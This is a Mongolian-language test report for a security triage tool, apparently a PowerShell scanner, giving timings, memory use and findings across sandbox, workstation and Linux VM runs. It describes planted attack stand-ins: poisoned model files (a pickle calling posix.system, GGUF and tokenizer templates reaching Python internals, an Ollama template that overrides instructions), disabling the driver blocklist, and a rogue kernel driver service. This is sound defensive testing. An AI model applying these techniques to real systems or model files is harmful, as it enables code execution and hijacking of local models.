тайланд (загвараараа), W23, W28 Sandbox-д давтагдахгүй. `-All`-тай run 35 секунд үргэлжилсэн.
Гарын үсгийн шалгалт Sandbox-ийн хэрэглэгчийн хавтас болон temp дахь дөрвөн binary уншсан бөгөөд
нэг нь гарын үсэггүй байсан (W36); model-ийн шалгалт хоёр файл уншсан, хоёулаа stand-in.

Хөгжүүлэгчийн ажлын машин дээр (elevated биш, зөвхөн `indicators`, тус бүр хоёр run) модуль
өмнө нь 10.3, 10.7 секунд, дараа нь 13.6, 13.7 секунд үргэлжилсэн. Эхний ноорог Downloads,
Desktop, temp-ийг `Get-ChildItem`-ээр хоёр дахь удаагаа гүйж, тэр модулийн run эхнээс нь дуустал 37 секунд болсон; одоо хэрэглэгчийн
хавтсуудыг `DirectoryInfo`-гоор нэг удаа гүйдэг (127,000 файлд 16 с-ийн оронд 4.7 с), гурван түвшин
гүн, build хавтасгүй, мөн модулийн temp хавтсыг аль хэдийн нэг удаа гүйж уншсан үр дүнг дахин ашигладаг. Эдгээр
хязгааргүй үед шалгалт Desktop дээрх хөгжүүлэгчийн өөрийн гарын үсэггүй build-ийн 134 гаралтыг
нэрлэсэн; хязгаартай үед зөвхөн нэгийг, түүнд зориулж суулгасан тестийн файлыг нэрлэсэн.

Ижил ажлын машин дээр бүтэн `-All` run, тус бүр хоёр удаа: өмнө нь 70 секунд, working set-ийн оргил
414-416 MB, дараа нь 73 секунд, 428-432 MB. Эхний ноорог GGUF эсвэл pickle файлыг бүтнээр нь уншиж,
`Test-Security.ps1`-ийн 500 MB-ийн төсвийг (N2) 561 MB-аар давсан; одоо model файлыг дахин ашигладаг
нэг buffer-ээр 1 MB-ийн цонхоор уншдаг.

Нэг удаагийн Linux VM дээр, root биш, хэрэглэгчийн Downloads болон cache-д дөрвөн model stand-in
суулгасан: `posix.system` дууддаг PyTorch маягийн pickle, template нь `__init__.__globals__` руу
хүрдэг GGUF файл, `__class__` руу хүрдэг Hugging Face `tokenizer_config.json`, зааврыг дарж бичдэг
Ollama-гийн template blob. Дөрвүүлээ finding болсон (гурав нь High, нэг нь Review), модуль өөр юу ч уншаагүй.

## Kernel driver-ийн шат (1.16.0)

Ижил суулгалтын script Windows Sandbox-д, driver-ийн шалгалтад зориулсан хоёр stand-in-тэй. Аль нь
ч юу ч ачаалдаггүй: blocklist-ийн утга бол registry-д бичих үйлдэл, driver service-ийг зөвхөн `MZ`-ээр
эхэлдэг 2 KB файл дээр үүсгэж, хэзээ ч эхлүүлээгүй.

| ID | Техник | Stand-in | Үр дүн |
|---|---|---|---|
| W39 | T1562.001 | `CI\Config\VulnerableDriverBlocklistEnable`-ийг 0 болгосон | Finding (drivers, Review) |
| W40 | T1543.003 | Файл нь `Users\Public`-д байгаа, автоматаар эхэлдэг kernel driver service | Finding (drivers, High: хэрэглэгч бичих эрхтэй хавтас; Review: уншиж болох гарын үсэггүй), файл `binary_hashes.txt`-д байна |

Эхний run W40-ийг алдсан бөгөөд алдаа цуглуулагчид байсан: service-ийг бүтэн замтай үүсгэсэн,
Windows үүнийг `\??\C:\Users\Public\...` гэж хадгалдаг, `Win32_SystemDriver` тэр NT хэлбэрээр нь
буцаадаг, шалгалт нээж чадаагүй замыг дүгнэх зүйлгүй гэж үзсэн. Одоо image замыг шалгах эсвэл hash
хийхээс өмнө хэвшүүлдэг (`\??\`, `\SystemRoot\`, Windows хавтастай харьцангуй зам, хашилт) бөгөөд
`tests/Test-Driver.ps1`-д долоон unit тохиолдол бий; хоёр дахь run хоёр finding-ийг хоёуланг нь
гаргасан. Бусад бүх stand-in 1.15.0-ийн шатныхтай адил гарч, `-All`-тай run 31 секунд үргэлжилсэн.
Sandbox-д ажиллаж буй эсвэл автоматаар эхэлдэг 155 driver бий; 151-ийг hash хийсэн.

Хөгжүүлэгчийн ажлын машин дээр (elevated биш) `drivers` 223 driver файлыг 3.7-4.1 секундэд
шалгаж, юу ч олоогүй, `hashes` 330 файлыг, үүнээс 219 нь driver, 3 секундэд hash хийсэн. Тэр run-ы
`ACPI.sys`-ийн SHA-256-ийг агуулсан feed hash-ийг нэрлэсэн нэг High IOC finding гаргасан нь
мэдэгдэж буй эмзэг driver-ийн явах зам юм. Бүтэн `-All` run, тус бүр хоёр удаа: өмнө нь 72, 76
секунд, working set-ийн оргил 430-442 MB, дараа нь 76, 78 секунд, 448-473 MB.

Linux-ийн модулийн шалгалтыг `tests/test-kernel-modules.sh`-ээр (taint-ийн үсэг, `/proc/modules`-ийн
туг, файлгүй ачаалагдсан module) болон цэвэр Linux VM дээр хэмжсэн бөгөөд тэнд юу ч гаргаагүй.
Энэ шатанд туршилтын хост дээр хүчээр ачаалсан эсвэл гарын үсэггүй module ачаалаагүй.

### Ажлын машин дээрх `-Quick` (1.14.0)

Windows 11, elevated биш, дараалсан гурван run: 15.4 с, 11.6 с, 10.9 с (эхний run хүйтэн дискнээс
уншдаг). Хамгийн удаан модулиуд нь `useractivity` (2.2-3.4 с), `persistence` (2.8-3.1 с);
1.13.0-оос хойш `external_ips.txt` бичдэг `network` 0.9-2.3 с үргэлжилсэн.

### Ижил ажлын машин administrator-оор (1.14.0)

Windows 11, elevated, `-All`, 58 секунд, exit 0, алдаагүй. Administrator эрхтэй run энгийн хэрэглэгчийн
уншиж чаддаггүй зүйлсийг уншсан: Security лог (процесс үүсгэлтийн event байгаа ч командын мөргүй
тул 4688-ын шалгалтад 36 event байсан ч дүгнэх зүйл байгаагүй), Defender-ийн төлөв (real-time
protection асаалттай, tamper protection асаалттай) болон түүний зургаан exclusion, аль нь ч autostart-ийн
дүрмүүдийн эрсдэлтэй гэж үздэг хавтаст байгаагүй. 20 MB-ийн анхдагч хэмжээтэй Security лог хоёр долоо хоногийн өмнөх хүртэл хамарсан.

43 finding, бүгд Review. 23 нь Desktop болон Temp дахь хөгжүүлэгчийн өөрийн төсөл, тестийн script-ийг
`obfscan` уншсанаас, нэг нь Android болон Gradle-ийн хэрэгслийн гинжний AppData-д хадгалдаг 22,233
executable-аас, найм нь хэрэглэгчийн shell-ээс эхлүүлсэн script-ээс гарсан бөгөөд үлдсэн нь эзний
өөрийн програм, тохиргоо тул энэ хуудас биш, эзэн нь баталгаажуулах ёстой. Хоёр нь цуглуулагчийн
алдааг илрүүлсэн бөгөөд хоёулаа 1.14.0-ийн дараа засагдсан:
Docker Desktop-ийн дөрвөн `wsl.exe ... -e ...` процессыг PowerShell-ийн encoded команд гэж уншсан, мөн
`Tatar.ps1`-ийн татсан хуулбарыг өөрийг нь интернэтээс ирсэн script гэж мэдээлсэн.
